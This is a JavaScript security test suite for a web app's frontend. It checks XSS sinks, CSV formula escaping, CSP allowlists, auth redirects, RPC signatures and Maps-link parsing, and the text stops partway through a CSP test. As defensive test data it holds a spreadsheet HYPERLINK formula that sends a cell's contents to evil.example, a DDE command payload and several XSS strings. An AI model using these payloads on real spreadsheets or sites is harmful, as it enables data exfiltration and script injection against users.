// Security agent: frontend attack cases (security/ATTACKS.md §10, F-03..F-10). Static checks of index.html and js/**,
// plus toCsv run against formula payloads. Browser-only cases (F-05 rendering, F-06 live URL) are in tests/E2E_CHECKLIST.md style:
// they need a live Supabase project. Open findings are `todo` tests; ids match security/REVIEW.md (phase 2b).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync, readdirSync, existsSync } from 'node:fs';
import { join, resolve } from 'node:path';
import { fileURLToPath, pathToFileURL } from 'node:url';

const ROOT = resolve(fileURLToPath(new URL('..', import.meta.url)));
const read = (p) => readFileSync(join(ROOT, p), 'utf8').replace(/\r\n/g, '\n');
const JS = readdirSync(join(ROOT, 'js')).filter((f) => f.endsWith('.js')).map((f) => ({ name: `js/${f}`, text: read(`js/${f}`) }));
const html = read('index.html');
const schema = read('supabase/schema.sql');
const stripComments = (s) => s.replace(/\/\*[\s\S]*?\*\//g, '').replace(/(^|[^:'"`])\/\/[^\n]*/g, '$1');

// ---------- F-04 XSS sinks ----------
test('F-04 no HTML/JS-string sinks anywhere in js/** or index.html', () => {
  const sinks = /\binnerHTML\b|\bouterHTML\b|insertAdjacentHTML|document\.write|\beval\s*\(|new\s+Function\b|set(?:Timeout|Interval)\s*\(\s*['"`]|\bsrcdoc\b|javascript:|createContextualFragment|\bsetHTML(?:Unsafe)?\b|parseFromString|user_metadata|\.style\s*=|setAttribute\(\s*['"](?:style|href|src|on\w+)['"]/;
  for (const { name, text } of JS) assert.doesNotMatch(stripComments(text), sinks, name);
  assert.doesNotMatch(html, /javascript:|srcdoc/);
});

test('F-04b index.html has no inline script or inline event handler; scripts are relative modules', () => {
  for (const [tag] of html.matchAll(/<script\b[^>]*>/g)) assert.match(tag, /^<script type="module" src="\.\/[\w/.-]+\.js">$/, tag);
  assert.doesNotMatch(html, /<script(?![^>]*\bsrc=)[^>]*>/, 'inline <script>');
  assert.doesNotMatch(html, /\son[a-z]+\s*=/i, 'inline on*= handler');
  assert.doesNotMatch(html, /\sstyle\s*=/i, 'inline style (blocked by style-src anyway)');
});

test('F-04c el() never turns data into markup: strings are appended as text, on* keys only take functions', () => {
  const dom = stripComments(read('js/dom.js'));
  const el = dom.slice(dom.indexOf('export function el('), dom.indexOf('export const ROLES'));
  assert.match(el, /n\.append\(/, 'children go through append (text nodes for strings)');
  assert.match(el, /k\.startsWith\('on'\)\)\s*n\.addEventListener/);
  // Every on* key passed to el() is an arrow function or a named function, never a string.
  for (const { name, text } of JS) {
    for (const [, v] of stripComments(text).matchAll(/\bon(?:click|dblclick|input|change|submit|reset|key\w+|mouse\w+|pointer\w+|focus\w*|blur|load|error)\s*:\s*([^,}\n]+)/g)) assert.match(v.trim(), /^(\(|[a-zA-Z_$][\w$]*\s*$|async\s)/, `${name}: on* value ${v}`);
  }
  // No caller hands data to href/src/action/formaction, the URL-bearing properties.
  for (const { name, text } of JS) {
    for (const [m] of text.matchAll(/el\(\s*'(?:a|iframe|img|form|object|embed|base|link|script)'[^)]*\)/g)) {
      assert.ok(name === 'js/dom.js' && /el\('a', \{ href: url, download: name \}\)/.test(m), `${name}: ${m}`);
    }
  }
});

// ---------- F-03 CSV ----------
const { toCsv } = await import(pathToFileURL(join(ROOT, 'js/report.js')).href);

// Minimal RFC 4180 reader for the test.
const parseCsv = (s) => {
  const rows = [[]];
  let cur = '', q = false;
  for (let i = 0; i < s.length; i++) {
    const ch = s[i];
    if (q) { if (ch === '"' && s[i + 1] === '"') { cur += '"'; i++; } else if (ch === '"') q = false; else cur += ch; }
    else if (ch === '"') q = true;
    else if (ch === ',') { rows.at(-1).push(cur); cur = ''; }
    else if (ch === '\r' && s[i + 1] === '\n') { rows.at(-1).push(cur); cur = ''; rows.push([]); i++; }
    else cur += ch;
  }
  rows.at(-1).push(cur);
  return rows;
};

test('F-03 toCsv neutralises every formula trigger and keeps one value per cell', () => {
  const payloads = [
    '=1+1', '+1+1', '-1+1', '@SUM(A1)', '\t=1+1', '\r=1+1', '=HYPERLINK("https://evil.example/?d="&B2,"Open")',
    "=cmd|' /C calc'!A0", '-2', 'a,b', 'say "hi"', 'line1\r\nline2', 'x\n=1+1', '"=1+1"', '', null, undefined, 0, -5,
  ];
  const rows = payloads.map((v) => ({ a: v, b: 'tail' }));
  const parsed = parseCsv(toCsv(rows, ['a', 'b']));
  assert.equal(parsed.length, payloads.length + 1, 'row count survives quotes, commas and newlines');
  parsed.slice(1).forEach((r, i) => {
    assert.equal(r.length, 2, `row ${i} keeps 2 cells`);
    assert.equal(r[1], 'tail');
    assert.doesNotMatch(r[0], /^[=+\-@\t\r]/, `cell ${JSON.stringify(payloads[i])} would run as a formula`);
  });
  assert.doesNotMatch(parseCsv(toCsv([{ 'x': 1 }], ['=evil']))[0][0], /^=/, 'header cells are escaped too');
});

test('F-03b every CSV download goes through toCsv; one Blob builder adds the BOM once', () => {
  for (const { name, text } of JS) {
    for (const [, arg] of text.matchAll(/\bdownload\(([^\n]*)/g)) {
      if (name === 'js/dom.js') continue; // the definition
      assert.match(arg, /^[^,]+,\s*toCsv\(/, `${name}: download(${arg}`);
    }
    if (name !== 'js/dom.js') assert.doesNotMatch(text, /new Blob|text\/csv|\\uFEFF|﻿/, `${name} builds its own file`);
  }
  assert.doesNotMatch(read('js/report.js'), /﻿|\\uFEFF/, 'toCsv adds no BOM');
});

// ---------- F-07 CSP ----------
const csp = Object.fromEntries(
  (html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/)?.[1] ?? '')
    .split(';').map((d) => d.trim().split(/\s+/)).filter((d) => d[0]).map(([k, ...v]) => [k, v]),
);

test('F-07 CSP meta: locked defaults, no inline/eval script, no plugins, no base or form hijack', () => {
  assert.deepEqual(csp['default-src'], ["'none'"]);
  for (const bad of ["'unsafe-inline'", "'unsafe-eval'", "'unsafe-hashes'", 'data:', 'blob:', '*', 'http:', 'https:']) {
    assert.ok(!csp['script-src']?.includes(bad), `script-src has ${bad}`);
  }
  assert.deepEqual(csp['base-uri'], ["'none'"]);
  assert.deepEqual(csp['object-src'], ["'none'"]);
  assert.deepEqual(csp['form-action'], ["'none'"]);
  assert.ok(!csp['style-src']?.includes("'unsafe-inline'"));
  assert.ok(html.indexOf('Content-Security-Policy') < html.indexOf('<script'), 'CSP meta precedes every script');
});

// The @supabase/ prefix plus the two exact files supabase-js 2.120.0 imports. Anything else on the CDN (the bare host,
// another package, an unpinned version) would let an HTML injection load a script gadget. Bumping supabase-js may need this list updated.
// Turnstile (js/gate.js) adds one exact file: Cloudflare's loader. The host alone would also allow every other script
// Cloudflare serves there. CSP ignores the query string, so ?render=explicit&onload=... still matches.
const SCRIPT_SRC = ["'self'", 'https://cdn.jsdelivr.net/npm/@supabase/',
  'https://cdn.jsdelivr.net/npm/tslib@2.8.1/+esm', 'https://cdn.jsdelivr.net/npm/iceberg-js@0.8.1/+esm',
  'https://challenges.cloudflare.com/turnstile/v0/api.js'];
const FRAME_SRC = ['https://challenges.cloudflare.com']; // the Turnstile widget's iframe; its paths change, so the host is pinned

test('F-07b script-src is exactly self, the @supabase/ path, two pinned jsDelivr files and the Turnstile loader (P2B-02)', () => {
  assert.deepEqual([...(csp['script-src'] ?? [])].sort(), [...SCRIPT_SRC].sort());
});

test('F-07b2 the F-07b allowlist rejects bare hosts, wildcards and unpinned or other files (self-check)', () => {
  const ok = (src) => SCRIPT_SRC.includes(src);
  for (const bad of ['https://cdn.jsdelivr.net', 'https://cdn.jsdelivr.net/', 'https://cdn.jsdelivr.net/npm/',
    'https://cdn.jsdelivr.net/npm/tslib/+esm', 'https://cdn.jsdelivr.net/npm/tslib@2/+esm', 'https://cdn.jsdelivr.net/npm/tslib@latest/+esm',
    'https://cdn.jsdelivr.net/npm/iceberg-js@0.8/+esm', 'https://cdn.jsdelivr.net/npm/tslib@2.8.1/', 'https://cdn.jsdelivr.net/gh/',
    'https://cdn.jsdelivr.net/npm/angular@1.8.3/angular.min.js', 'https:', '*',
    'https://challenges.cloudflare.com', 'https://challenges.cloudflare.com/', 'https://challenges.cloudflare.com/turnstile/',
    'https://challenges.cloudflare.com/turnstile/v0/', 'https://*.cloudflare.com', 'http://challenges.cloudflare.com/turnstile/v0/api.js',
  ]) assert.ok(!ok(bad), bad);
});

test('F-07g frame-src is exactly the Turnstile host; nothing else may be framed into the page', () => {
  assert.deepEqual(csp['frame-src'], FRAME_SRC);
  assert.equal(csp['child-src'], undefined, 'child-src would widen frames and workers');
});

// Both CSPs (meta and _headers) must name exactly the host of SUPABASE_URL, so the CSP and js/config.js cannot drift apart.
// 'self' is for POST /api/verify (Turnstile). It allows every same-origin URL, so CI-13 keeps functions/ to that one route.
test('F-07c connect-src in both CSPs is exactly self and the SUPABASE_URL host, never a wildcard (P2B-04)', async () => {
  const { SUPABASE_URL } = await import(pathToFileURL(join(ROOT, 'js/config.js')).href);
  assert.match(SUPABASE_URL, /^https:\/\/[a-z0-9]+\.supabase\.co\/?$/, 'js/config.js SUPABASE_URL is not a real project URL yet');
  const host = new URL(SUPABASE_URL).host;
  const policies = { 'index.html meta': html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/)?.[1] };
  if (existsSync(join(ROOT, '_headers'))) policies._headers = read('_headers').match(/Content-Security-Policy:\s*([^\n]+)/)?.[1];
  for (const [where, policy] of Object.entries(policies)) {
    const srcs = (policy ?? '').split(';').map((d) => d.trim().split(/\s+/)).find(([k]) => k === 'connect-src')?.slice(1) ?? [];
    assert.ok(srcs.length, `${where}: no connect-src`);
    assert.equal(srcs.filter((s) => s === "'self'").length, 1, `${where}: connect-src needs 'self' once, for /api/verify`);
    for (const s of srcs.filter((x) => x !== "'self'")) {
      assert.doesNotMatch(s, /\*/, `${where}: wildcard ${s}`);
      assert.match(s, /^(https|wss):\/\//, `${where}: ${s} is not an https or wss URL`);
      assert.equal(new URL(s).host, host, `${where}: ${s} is not ${host}`);
    }
  }
});

test('F-07d framing is blocked: _headers sends frame-ancestors none (F-09 from phase 2)', () => {
  assert.ok(existsSync(join(ROOT, '_headers')), '_headers missing');
  const h = read('_headers');
  assert.match(h, /frame-ancestors 'none'/);
  assert.match(h, /X-Content-Type-Options:\s*nosniff/i);
  // Location only for this site (the check-in zone check); camera, microphone and payment stay off.
  assert.match(h, /^\s*Permissions-Policy: geolocation=\(self\), camera=\(\), microphone=\(\), payment=\(\)\s*$/m);
  assert.match(read('.github/workflows/ci-deploy.yml'), /cp [^\n]*_headers[^\n]*_site/);
});

test('F-07f the _headers CSP equals the meta CSP plus frame-ancestors (both apply; a drift silently breaks or weakens one)', (t) => {
  if (!existsSync(join(ROOT, '_headers'))) return t.skip('_headers not present');
  const meta = html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/)[1];
  const header = read('_headers').match(/Content-Security-Policy:\s*([^\n]+)/)?.[1] ?? '';
  const norm = (s) => s.split(';').map((d) => d.trim().replace(/\s+/g, ' ')).filter((d) => d && !d.startsWith('frame-ancestors')).sort();
  assert.deepEqual(norm(header), norm(meta));
  assert.match(header, /frame-ancestors 'none'/);
});

test('F-07e supabase-js is imported from an exact, immutable version', () => {
  const api = read('js/api.js');
  const imports = [...api.matchAll(/from '(https:[^']+)'/g)].map((m) => m[1]);
  assert.ok(imports.length >= 1);
  for (const u of imports) assert.match(u, /^https:\/\/cdn\.jsdelivr\.net\/npm\/@supabase\/supabase-js@\d+\.\d+\.\d+\/\+esm$/, u);
  for (const { name, text } of JS) if (name !== 'js/api.js') assert.doesNotMatch(text, /from 'https?:/, `${name} imports remote code`);
});

// ---------- F-08 auth ----------
test('F-08 auth: PKCE, constant redirectTo, sign-out calls supabase signOut, URL params never pick the redirect', () => {
  const api = read('js/api.js');
  const app = read('js/app.js');
  assert.match(api, /createClient\([^)]*flowType:\s*'pkce'/);
  assert.match(api, /createClient\([^)]*storage:\s*(window\.)?sessionStorage\b/, 'P2B-03: session ends with the tab (shared PCs)');
  assert.match(app, /redirectTo:\s*location\.origin \+ location\.pathname\b/);
  assert.match(app, /provider:\s*'google'/);
  assert.match(app, /btn-logout'\)\.addEventListener\('click', \(\) => sb\.auth\.signOut\(/);
  assert.doesNotMatch(app, /get\('(redirect|next|return|url|to)'\)/);
  assert.match(app, /onAuthStateChange\([\s\S]*SIGNED_OUT[\s\S]*location\.reload\(\)/, 'sign-out in another tab wipes the rendered data');
});

test('F-06 a crafted ?error_description= link cannot put attacker text on the page (P2B-01)', () => {
  const app = read('js/app.js');
  assert.doesNotMatch(app, /fail\(`[^`]*\$\{urlError\}/);
});

// ---------- F-09 errors ----------
test('F-09 every error code the server raises has fixed text; unknown errors show a generic line through textContent', () => {
  const dom = read('js/dom.js');
  const raised = new Set([...schema.matchAll(/raise exception '([a-z_]+)'/g)].map((m) => m[1]));
  for (const code of raised) assert.match(dom, new RegExp(`\\b${code}:\\s*['"]`), `no text for ${code}`);
  assert.match(dom, /\$\('#alert'\)\.textContent = errorText\(e\)/);
  assert.match(dom, /\?\? 'Something went wrong/);
});

// ---------- role gating / contract conformance ----------
// Split `src` at top-level commas, skipping strings, template literals and nested brackets.
const splitTop = (src) => {
  const out = [];
  let depth = 0, cur = '';
  for (let i = 0; i < src.length; i++) {
    const ch = src[i];
    if (`'"\``.includes(ch)) {
      let j = i + 1;
      while (j < src.length && src[j] !== ch) j += src[j] === '\\' ? 2 : 1;
      cur += src.slice(i, j + 1); i = j; continue;
    }
    if ('([{'.includes(ch)) depth++;
    if (')]}'.includes(ch)) depth--;
    if (ch === ',' && depth === 0) { out.push(cur.trim()); cur = ''; } else cur += ch;
  }
  if (cur.trim()) out.push(cur.trim());
  return out;
};
// The balanced {...} or (...) starting at src[i]; returns its inside.
const inside = (src, i) => {
  let depth = 0;
  for (let j = i; j < src.length; j++) {
    if ('([{'.includes(src[j])) depth++;
    if (')]}'.includes(src[j]) && --depth === 0) return src.slice(i + 1, j);
  }
  throw new Error(`unbalanced at ${i}`);
};

// RPC name -> [{ name, optional }] from the SQL signatures (param types may contain parens, e.g. numeric(2,1)).
const fnParams = Object.fromEntries([...schema.matchAll(/create or replace function public\.(\w+)\(/g)].map((m) => {
  const args = inside(schema, m.index + m[0].length - 1);
  return [m[1], splitTop(args).map((p) => ({ name: p.split(/\s+/)[0], optional: /\sdefault\s|=/.test(p) }))];
}));

// Top-level keys of an object literal body; spreads are resolved inside the same file (`...f` with `const f = g()` and
// `const g = () => ({...})`, or `...(cond && {...})`). An unreadable key is returned as '?' so the test fails loudly.
const literalKeys = (body, file) => splitTop(body).flatMap((seg) => {
  if (seg.startsWith('...')) {
    const expr = seg.slice(3).trim();
    if (expr.startsWith('(')) return literalKeys(inside(expr, expr.indexOf('{')), file);
    const call = file.match(new RegExp(`const ${expr} = (\\w+)\\(\\)`))?.[1];
    const def = call && file.match(new RegExp(`const ${call} = \\(\\) => \\(\\{`));
    return def ? literalKeys(inside(file, def.index + def[0].length - 1), file) : ['?'];
  }
  return [seg.match(/^(\w+)\s*(?::|$)/)?.[1] ?? '?'];
});

// Every rpc('name', {...}) call in js/*.js with the argument keys it sends.
const rpcCalls = JS.flatMap(({ name, text }) => [...text.matchAll(/\brpc\('(\w+)'\s*(,\s*)?/g)].map((m) => {
  const at = m.index + m[0].length;
  const keys = !m[2] ? [] : text[at] === '{' ? literalKeys(inside(text, at), text) : ['?'];
  return { file: name, line: text.slice(0, m.index).split('\n').length, fn: m[1], keys };
}));

// Calls whose argument names do not match the SQL signature (unknown, missing required, or extra keys).
const rpcMismatches = rpcCalls.flatMap((c) => {
  const params = fnParams[c.fn];
  if (!params) return [`${c.file}:${c.line} ${c.fn}: no such public RPC`];
  const names = params.map((p) => p.name);
  const extra = c.keys.filter((k) => !names.includes(k));
  const missing = params.filter((p) => !p.optional && !c.keys.includes(p.name)).map((p) => p.name);
  return extra.length || missing.length ? [`${c.file}:${c.line} ${c.fn}(${names}) got {${c.keys}}`] : [];
});

test('RG-01 the page reads only profiles and status_codes, writes only through RPCs, and calls only public RPCs', () => {
  for (const { name, text } of JS) {
    for (const [, t] of text.matchAll(/\.from\('(\w+)'\)/g)) assert.ok(['profiles', 'status_codes'].includes(t), `${name} reads ${t}`);
    assert.doesNotMatch(text, /\.from\([^)]*\)\s*\.(insert|update|upsert|delete)\(/, `${name} writes a table directly`);
    for (const [, fn] of text.matchAll(/\brpc\('(\w+)'/g)) assert.ok(fn in fnParams, `${name} calls unknown RPC ${fn}`);
  }
});

test('RG-02 sections are gated to the contract roles (the server enforces the same: db.attack I-09/I-10)', () => {
  const app = read('js/app.js');
  const roles = (id) => app.match(new RegExp(`\\b${id}: \\{[^}]*roles: (ALL|\\[[^\\]]*\\])`))?.[1];
  assert.equal(roles('my'), 'ALL');
  assert.equal(roles('mark'), "['supervisor', 'hr']");
  for (const id of ['reports', 'people', 'codes', 'audit']) assert.equal(roles(id), "['hr']", id);
  assert.match(app, /for \(const id of allowed\) SECTIONS\[id\]\.mod\.init\(\)/, 'only allowed sections initialise');
  assert.match(app, /allowed\.includes\(want\) \? want :/, 'a typed #hash cannot open a section the role lacks');
});

// Catches P2B-05-style bugs: a wrong, missing or extra argument name makes PostgREST find no function and the call fail.
test('RG-03 every rpc() call in js/*.js sends exactly the parameter names of its SQL signature', () => {
  assert.ok(rpcCalls.length >= 10, `found only ${rpcCalls.length} rpc() calls: the scanner is broken`);
  assert.deepEqual(fnParams.get_audit?.map((p) => `${p.name}${p.optional ? '?' : ''}`), ['p_from', 'p_to', 'p_employee?', 'p_limit?', 'p_offset?']);
  assert.deepEqual(rpcMismatches, []);
});

// Cloudflare's dummy site keys (1x.. pass, 2x.. block, 3x.. force a challenge) make the gate meaningless or lock everyone out.
const TURNSTILE_TEST_KEY = /^[123]x0{20}[A-F]{2}$/;
const siteKeyOk = (k) => k === '' || (/^0x[\w-]{20,}$/.test(k) && !TURNSTILE_TEST_KEY.test(k));
test('F-10 TURNSTILE_SITE_KEY is empty (gate off) or a real site key, never a Cloudflare dummy test key', async () => {
  const { TURNSTILE_SITE_KEY } = await import(pathToFileURL(join(ROOT, 'js/config.js')).href);
  assert.ok(siteKeyOk(TURNSTILE_SITE_KEY), `js/config.js TURNSTILE_SITE_KEY ${TURNSTILE_SITE_KEY} is a dummy or malformed key`);
});

test('F-10b the F-10 rule refuses every Cloudflare dummy site key and accepts empty or a real-shaped key (self-check)', () => {
  for (const k of ['1x00000000000000000000AA', '2x00000000000000000000AB', '1x00000000000000000000BB', '2x00000000000000000000BB', '3x00000000000000000000FF']) {
    assert.ok(TURNSTILE_TEST_KEY.test(k) && !siteKeyOk(k), k);
  }
  const realShaped = '0x4' + 'A'.repeat(7) + 'x'.repeat(14); // built, so CI-01 does not read it as a real key
  assert.ok(!TURNSTILE_TEST_KEY.test(realShaped) && siteKeyOk(realShaped) && siteKeyOk(''));
  for (const bad of [' ', '0x', 'YOUR_SITE_KEY', '1x00000000000000000000AA ']) assert.ok(!siteKeyOk(bad), bad);
});

// S-07: the idle and 8 h limits run in the browser only (server-side limits are a Supabase Pro feature). What the client
// can do it must do: a timeout ends the Supabase session (signOut revokes this session's refresh token, best effort),
// then reloads so no copy of the data stays in memory. Timer values are pinned by tests/session.test.js S-01.
test('F-11 a session timeout calls supabase signOut and then reloads, even if signOut fails', () => {
  const app = read('js/app.js'), ses = read('js/session.js');
  const end = app.match(/async function endSession\(\) \{([\s\S]*?)\n\}/)?.[1] ?? '';
  assert.match(end, /try \{\s*await sb\.auth\.signOut\(\{ scope: '(local|global)' \}\);\s*\} finally \{\s*location\.reload\(\);\s*\}/, 'endSession: signOut, then reload in finally');
  assert.match(app, /session\.start\(\{ onEnd: endSession\b/, 'the timer is wired to endSession');
  assert.match(ses, /if \(reason !== 'manual'\) \{[^}]*onEnd\(reason\);/, 'every non-manual end (idle, max, another tab) calls onEnd');
  assert.doesNotMatch(ses, /innerHTML|\.style\b|setAttribute\(\s*'style'/, 'panel text and look stay CSP-clean');
});

// ---------- Spec N (39fb341): Google Maps links (THREAT_MODEL 5.29) ----------
// The address is built only from finite numbers on the globe, pasted text is read and never fetched or opened, and the
// link opens with no opener and no referrer. Hostile values: anything a row, a paste or a tampered reply could carry.
const geo = () => import(pathToFileURL(join(ROOT, 'js/geo.js')).href);
const MAPS_FORM = /^https:\/\/www\.google\.com\/maps\/search\/\?api=1&query=(-?\d+(?:\.\d+)?(?:e-\d+)?),(-?\d+(?:\.\d+)?(?:e-\d+)?)$/;
const HOSTILE = [NaN, Infinity, -Infinity, '12', '12.97', ' 12', '', null, undefined, true, {}, [], [12], { valueOf: () => 12 }, 12n,
  180.000001, -180.000001, 1e308, -1e308, '12,77"><img src=x onerror=alert(1)>', 'javascript:alert(1)',
  '12&query=evil', Symbol.iterator, () => 12, new Number(12)];

test('FM-01 mapsUrl gives the one Google Maps form for finite numbers on the globe and "" for anything else', async () => {
  const { mapsUrl } = await geo();
  for (const [lat, lng] of [[0, 0], [90, 180], [-90, -180], [12.9716, 77.5946], [-0, 0], [13.08271357913, 80.27072468024], [1e-7, -1e-7]]) {
    const u = mapsUrl(lat, lng), m = u.match(MAPS_FORM);
    assert.ok(m, `${lat},${lng} -> ${u}`);
    assert.deepEqual([Number(m[1]), Number(m[2])], [lat + 0, lng + 0]);
    assert.equal(new URL(u).searchParams.get('query'), `${m[1]},${m[2]}`);
  }
  for (const bad of [90.000001, -90.000001]) assert.equal(mapsUrl(bad, 77.5), '', `lat ${bad}`);
  for (const bad of HOSTILE) {
    assert.equal(mapsUrl(bad, 77.5), '', `lat ${String(bad?.toString?.() ?? typeof bad)}`);
    assert.equal(mapsUrl(12.9, bad), '', `lng ${String(bad?.toString?.() ?? typeof bad)}`);
  }
  // Fuzz: whatever goes in, the result is "" or exactly the form.
  const pick = () => [Math.random() * 400 - 200, HOSTILE[Math.floor(Math.random() * HOSTILE.length)]][Math.floor(Math.random() * 2)];
  for (let i = 0; i < 5000; i++) { const u = mapsUrl(pick(), pick()); assert.ok(u === '' || MAPS_FORM.test(u), u); }
});

test('FM-02 parseMapsText never opens or fetches anything, and returns only numbers on the globe or a problem', async (t) => {
  const { parseMapsText } = await geo();
  const calls = [];
  const trap = (name) => function () { calls.push(name); throw new Error(`${name} called`); };
  const saved = {};
  for (const name of ['fetch', 'XMLHttpRequest', 'Image', 'WebSocket', 'EventSource', 'open', 'importScripts']) {
    saved[name] = Object.getOwnPropertyDescriptor(globalThis, name);
    Object.defineProperty(globalThis, name, { value: trap(name), configurable: true, writable: true });
  }
  t.after(() => { for (const [name, d] of Object.entries(saved)) d ? Object.defineProperty(globalThis, name, d) : delete globalThis[name]; });
  const inputs = ['12.97160, 77.59460', '12.9716 77.5946', 'https://maps.app.goo.gl/AbCdEf123', 'https://goo.gl/maps/xyz', 'maps.app.goo.gl/x',
    'https://www.google.com/maps/place/X/@12.9,77.5,17z/data=!3d12.97!4d77.59', 'https://www.google.com/maps?q=12.97,77.59',
    'https://www.google.com/maps/search/?api=1&query=12.97%2C77.59', 'https://evil.example/maps/@12.9,77.5,15z', 'javascript:alert(1)',
    'data:text/html,<script>alert(1)</script>', 'http://127.0.0.1/maps/@1,1,1z', 'https://www.google.com/maps/@91,77,15z', '12,77"><img src=x>',
    '<img src=x onerror=alert(1)>', '', null, undefined, 42, { toString: () => '12, 77' }, 'https://www.google.com/maps/@%E0%A4%A,1,1z'];
  for (const input of inputs) {
    const r = parseMapsText(input);
    const keys = Object.keys(r).sort().join();
    assert.ok(keys === 'lat,lng' || keys === 'problem', `${String(input)}: ${keys}`);
    if (keys === 'problem') assert.equal(typeof r.problem, 'string');
    else assert.ok(typeof r.lat === 'number' && typeof r.lng === 'number' && Math.abs(r.lat) <= 90 && Math.abs(r.lng) <= 180, String(input));
  }
  assert.deepEqual(calls, []);
  for (const short of inputs.slice(2, 5)) assert.ok(parseMapsText(short).problem, `${short}: a short link fills in nothing`);
  // And statically: the location rules and the zone screen hold no network or navigation call at all.
  for (const f of ['js/geo.js', 'js/zones.js']) {
    assert.doesNotMatch(stripComments(read(f)), /\bfetch\s*\(|XMLHttpRequest|new\s+Image\b|sendBeacon|WebSocket|EventSource|window\.open|\blocation\s*\.\s*(?:href|assign|replace)|\blocation\s*=|import\s*\(/, f);
  }
  const fill = read('js/zones.js').match(/function fillFromPaste\(\) \{([\s\S]*?)\n\}/)?.[1] ?? '';
  assert.match(fill, /parseMapsText\(\$\('#zone-paste'\)\.value\)/, 'the pasted text goes only to parseMapsText');
  assert.match(fill, /\$\('#zone-lat'\)\.value = String\(got\.lat\);\s*\$\('#zone-lng'\)\.value = String\(got\.lng\);/, 'only the numbers go into the form');
});

test('FM-03 every new-tab link is the Maps link: href only from mapsUrl, rel "noopener noreferrer", text not HTML', async (t) => {
  const made = [];
  const saved = Object.getOwnPropertyDescriptor(globalThis, 'document');
  Object.defineProperty(globalThis, 'document', { configurable: true, writable: true,
    value: { createElement: (tag) => { const a = { tag, attrs: {}, setAttribute(k, v) { this.attrs[k] = v; } }; made.push(a); return a; } } });
  t.after(() => (saved ? Object.defineProperty(globalThis, 'document', saved) : delete globalThis.document));
  const { mapsLink, positionBits } = await import(pathToFileURL(join(ROOT, 'js/dom.js')).href);
  const { mapsUrl } = await geo();
  const a = mapsLink(12.97, 77.59, '<b>Office</b>');
  assert.deepEqual({ tag: a.tag, href: a.href, target: a.target, rel: a.rel, text: a.textContent },
    { tag: 'a', href: mapsUrl(12.97, 77.59), target: '_blank', rel: 'noopener noreferrer', text: 'View on Google Maps' });
  assert.equal(a.innerHTML, undefined);
  for (const bad of HOSTILE) {
    assert.equal(mapsLink(bad, 77.59, 'x'), '');
    assert.deepEqual(positionBits(bad, 77.59, 10, 'x'), [], 'a position the browser cannot trust shows nothing');
  }
  assert.equal(made.length, 1, 'no element is made for a value that is not a usable number');
  // Statically: '_blank' appears only in mapsLink, next to the rel and an href from mapsUrl.
  const blanks = JS.flatMap(({ name, text }) => [...stripComments(text).matchAll(/_blank/g)].map(() => name));
  assert.deepEqual(blanks, ['js/dom.js']);
  assert.doesNotMatch(html, /_blank|target=/, 'index.html opens no new tab');
  const body = read('js/dom.js').match(/export function mapsLink\(lat, lng, who\) \{([\s\S]*?)\n\}/)?.[1] ?? '';
  assert.match(body, /const href = mapsUrl\(lat, lng\);\s*if \(!href\) return '';/);
  assert.match(body, /a\.rel = 'noopener noreferrer';/);
  assert.deepEqual([...body.matchAll(/a\.href = (\w+);/g)].map((m) => m[1]), ['href']);
});

// T-150 (Low, fixed in bef9003): the plain-numbers pattern used to backtrack on long runs of spaces (30,000 spaces: about 1.5 s).
// Now one separator pattern, a MAX_PASTE cap checked before any pattern, and a matching maxlength on #zone-paste.
test('FM-04 a long paste is answered at once, at the cap and beyond it (T-150)', async () => {
  const { parseMapsText, MAX_PASTE } = await geo();
  for (const text of [`1${' '.repeat(MAX_PASTE - 2)}x`, `1${' '.repeat(30000)}x`, `1${' \t'.repeat(MAX_PASTE / 2 - 2)}, x`, `https://www.google.com/maps/@${'1'.repeat(MAX_PASTE - 40)}x`]) {
    const started = performance.now();
    assert.ok(parseMapsText(text).problem, 'no numbers from junk');
    assert.ok(performance.now() - started < 100, `a ${text.length}-character paste took over 100 ms`);
  }
  assert.match(html, new RegExp(`<input id="zone-paste"[^>]*\\bmaxlength="${MAX_PASTE}"`), 'the box stops at the same cap');
});

// ---------- Spec O: the map inside the app (THREAT_MODEL 5.30) ----------
// One new host (OSM tiles) in img-src and nowhere else, Leaflet only from the repo with pinned hashes, and no name ever reaches
// Leaflet as HTML (bindTooltip, bindPopup, setContent and divIcon html all take HTML strings).
const TILE = 'https://tile.openstreetmap.org';
const cspDirectives = (p) => Object.fromEntries((p ?? '').split(';').map((s) => s.trim()).filter(Boolean).map((d) => { const [k, ...v] = d.split(/\s+/); return [k, v]; }));
// Both policies as committed before Spec O (at 834574e).
const CSP_BEFORE_O = {
  'default-src': ["'none'"],
  'script-src': ["'self'", 'https://cdn.jsdelivr.net/npm/@supabase/', 'https://cdn.jsdelivr.net/npm/tslib@2.8.1/+esm',
    'https://cdn.jsdelivr.net/npm/iceberg-js@0.8.1/+esm', 'https://challenges.cloudflare.com/turnstile/v0/api.js'],
  'connect-src': ["'self'", 'https://vthxvazuzshcetnjihxy.supabase.co'],
  'frame-src': ['https://challenges.cloudflare.com'],
  'style-src': ["'self'"],
  'img-src': ["'self'", 'data:'],
  'base-uri': ["'none'"], 'form-action': ["'none'"], 'object-src': ["'none'"],
};
const LEAFLET_DIR = 'vendor/leaflet-1.9.4';
const mapJs = () => JS.filter(({ text }) => /\bL\.(?:map|tileLayer|marker|circle|divIcon)\s*\(|\.bind(?:Tooltip|Popup)\s*\(|leaflet/i.test(stripComments(text)));
const oLanded = () => existsSync(join(ROOT, LEAFLET_DIR)) || mapJs().length > 0;

test('OM-01 CSP: Spec O adds exactly one host, the OSM tiles, in img-src only; the page still sends no referrer', () => {
  const policies = { 'index.html meta': [html.match(/<meta http-equiv="Content-Security-Policy" content="([^"]+)">/)?.[1], {}] };
  if (existsSync(join(ROOT, '_headers'))) {
    policies._headers = [read('_headers').match(/Content-Security-Policy:\s*([^\n]+)/)?.[1], { 'frame-ancestors': ["'none'"] }];
    assert.match(read('_headers'), /^\s*Referrer-Policy: no-referrer\s*$/m, 'the page keeps no-referrer (only the tile layer sends its origin)');
  }
  for (const [name, [policy, extra]] of Object.entries(policies)) {
    const d = cspDirectives(policy);
    const img = d['img-src'] ?? [];
    assert.ok(img.filter((x) => x === TILE).length <= 1, `${name}: the tile host once`);
    assert.deepEqual({ ...d, 'img-src': img.filter((x) => x !== TILE) }, { ...CSP_BEFORE_O, ...extra }, `${name}: nothing else changed`);
    if (oLanded()) assert.ok(img.includes(TILE), `${name}: the map is in, so img-src names ${TILE}`);
  }
